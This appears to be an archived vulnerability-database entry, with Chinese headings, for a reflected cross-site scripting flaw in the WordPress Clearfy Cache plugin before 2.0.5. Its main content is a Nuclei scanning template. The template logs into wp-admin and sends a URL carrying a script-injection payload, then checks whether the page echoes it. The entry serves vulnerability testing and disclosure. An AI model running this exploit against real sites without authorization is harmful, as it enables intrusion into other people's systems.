---
title: 'clearfy-cache-xss: WordPress Clearfy Cache <2.0.5 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Clearfy Cache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/clearfy-cache-xss.yaml
biupoc_url: https://poc.biu.life/ti/UPwTPXSPIp6azOoh7W8T88ZDXKAXGR3yowIcG3hJVkpLk1qzIP5h2vskwpmFhTxGNRax9JYsForJ6eO485105nbR18CgnrwFhFziZU-JvykGkk6mL5x9WNw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/clearfy-cache-xss.yaml
- https://patchstack.com/database/wordpress/plugin/clearfy/vulnerability/wordpress-clearfy-cache-plugin-2-0-4-reflected-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/clearfy/clearfy-cache-204-reflected-cross-site-scripting
- https://wpscan.com/plugin/clearfy/
- https://blog.sucuri.net/2022/06/vulnerability-patch-roundup-june-2022.html
- https://solidwp.com/blog/wordpress-vulnerability-report-june-22-2022/
- https://s4e.io/tools/wordpress-clearfy-cache-cross-site-scripting
---

# clearfy-cache-xss: WordPress Clearfy Cache <2.0.5 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UPwTPXSPIp6azOoh7W8T88ZDXKAXGR3yowIcG3hJVkpLk1qzIP5h2vskwpmFhTxGNRax9JYsForJ6eO485105nbR18CgnrwFhFziZU-JvykGkk6mL5x9WNw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Clearfy Cache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Clearfy Cache 2.0.5 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: clearfy-cache-xss

info:
  name: WordPress Clearfy Cache <2.0.5 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress Clearfy Cache 2.0.5 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/a59e7102-13d6-4f1e-b7b1-75eae307e516
    - https://wordpress.org/plugins/clearfy
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: xss,wp,wordpress,authenticated,clearfy-cache,wpscan,wp-plugin,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=gonzales-wbcr_clearfy&action=index&wbcr_assets_manager=1&a"><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(1)</script>'
          - "Webcraftic Clearfy - WordPress optimization plugin"
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f2de9886028a2856da3814fedf1c739a6b55cd0165cb85817757ab5f025985f9022100b4069987ba27469b9ffcdcfe02ba3f2bd636ff51e4bc088707d8efd9c3c1fe1d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_clearfy-cache-xss-wordpress-clearfy-cache-2-0-5-cross-site-scripting.yaml`](../../pocs/2025/2025_clearfy-cache-xss-wordpress-clearfy-cache-2-0-5-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/clearfy-cache-xss.yaml
- https://patchstack.com/database/wordpress/plugin/clearfy/vulnerability/wordpress-clearfy-cache-plugin-2-0-4-reflected-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/clearfy/clearfy-cache-204-reflected-cross-site-scripting
- https://wpscan.com/plugin/clearfy/
- https://blog.sucuri.net/2022/06/vulnerability-patch-roundup-june-2022.html
- https://solidwp.com/blog/wordpress-vulnerability-report-june-22-2022/
- https://s4e.io/tools/wordpress-clearfy-cache-cross-site-scripting
